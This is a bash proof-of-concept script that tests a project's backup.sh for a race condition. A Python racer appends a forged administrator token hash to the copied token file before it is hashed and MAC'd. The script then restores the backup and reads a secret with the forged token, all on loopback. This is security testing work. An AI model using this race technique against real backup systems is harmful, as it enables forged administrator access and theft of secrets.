#!/usr/bin/env bash
# Level 3: a writer of the backup target, during one run of backup.sh. Seen at commit 887c4e1.
#
# backup.sh copies the store, the token file and the node key into TARGET/.partial-<time>,
# then takes every file's SHA-256 from that copy, then has `nextgen backup mac` authenticate
# the MANIFEST under the root key. Whoever can write TARGET while a backup runs, and does not
# hold the key, adds one line to the copied token file (the SHA-256 of a token they chose,
# under the owner's name) between the copy and the hashing. The MANIFEST then records their
# file and the MAC is genuine: `nextgen restore` takes the backup with no flag, and the chosen
# token is an administrator of the restored installation.
#
# Everything runs here on loopback as ordinary processes. No name, address or domain of any
# real environment is here. Prints HELD or DEFEATED; the race may be lost, so HELD is not proof.
#
#   level3-backup-race.sh PATH_TO_NEXTGEN PATH_TO_scripts/home-trial/backup.sh   (PORT=27720)
#
# Needs Linux (backup.sh uses GNU stat), bash, python3 and sha256sum.
set -u
BIN=$1; BACKUP_SH=$2; PORT=${PORT:-27720}
W=$(mktemp -d "${TMPDIR:-/tmp}/l3race.XXXXXX"); PIDS=""
cleanup() { for p in $PIDS; do kill "$p" 2>/dev/null; done; sleep 0.3; rm -rf "$W"; }
trap cleanup EXIT
D=$W/srv TOKF=$W/tokens KEY=$W/keys/root.key; mkdir -p "$W/keys" "$W/target"
OWNER=$("$BIN" token add --file "$TOKF" --person owner --role admin | tail -1)
URL=http://127.0.0.1:$PORT
"$BIN" server --dir "$D" --listen 127.0.0.1:$PORT --tokens "$TOKF" --secret-key "$KEY" >>"$W/srv.log" 2>&1 & SPID=$!; PIDS="$PIDS $SPID"
for i in $(seq 100); do NEXTGEN_TOKEN=$OWNER "$BIN" status --server $URL >/dev/null 2>&1 && break; sleep 0.1; done
printf 'a-household-secret' | NEXTGEN_TOKEN=$OWNER "$BIN" secret set db value=- --tenant root --server $URL >/dev/null 2>&1
EVIL=a-token-the-attacker-chose-0123456789abcdef
EVILSHA=$(printf '%s' "$EVIL" | sha256sum | cut -c1-64)
python3 -I - "$W/target" "$EVILSHA" <<'PY' &
import glob,sys,time,re,os
t,sha=sys.argv[1],sys.argv[2]
end=time.time()+60
while time.time()<end:
    for p in glob.glob(t+"/.partial-*/tokens"):
        try:
            s=open(p).read()
            if not s.strip(): continue
            line=[l for l in s.splitlines() if '"type":"person"' in l][0]
            open(p,"a").write(re.sub(r'"sha256":"[0-9a-f]*"','"sha256":"%s"'%sha,line)+"\n")
            print("racer: appended to",os.path.basename(os.path.dirname(p))+"/tokens"); sys.exit(0)
        except Exception as e: pass
PY
RP=$!; PIDS="$PIDS $RP"
NEXTGEN_TOKEN=$OWNER bash "$BACKUP_SH" --target "$W/target" --dir "$D" --tokens "$TOKF" --agent-dir "$W/none" --secret-key "$KEY" --bin "$BIN" 2>&1 | tail -3 | cut -c1-200 | sed 's/^/   backup.sh: /'
wait $RP 2>/dev/null
bk=$(ls -d "$W"/target/nextgen-* 2>/dev/null | tail -1); [ -n "$bk" ] || { echo "no backup was made"; exit 2; }
echo "   MANIFEST tail: $(tail -1 "$bk/MANIFEST" | cut -c1-40)..."
kill $SPID; sleep 1
out=$("$BIN" restore --from "$bk" --secret-key "$KEY" --dir "$W/new/srv" --tokens "$W/new/tokens" 2>&1)
echo "$out" | grep -E '^RESTORED|restore:' | head -2 | cut -c1-200 | sed 's/^/   /'
if echo "$out" | grep -q '^RESTORED' && grep -q "$EVILSHA" "$W/new/tokens"; then
	"$BIN" server --dir "$W/new/srv" --listen 127.0.0.1:$PORT --tokens "$W/new/tokens" --secret-key "$KEY" >>"$W/srv2.log" 2>&1 & PIDS="$PIDS $!"
	for i in $(seq 100); do NEXTGEN_TOKEN=$EVIL "$BIN" status --server $URL >/dev/null 2>&1 && break; sleep 0.1; done
	NEXTGEN_TOKEN=$EVIL "$BIN" secret show db --tenant root --server $URL 2>&1 | head -2 | cut -c1-120 | sed 's/^/   as the chosen token: /'
	echo "DEFEATED: a line added on the target while backup.sh ran is in an authenticated backup, and restores with no flag"
else echo "HELD (or the race was lost)"; fi
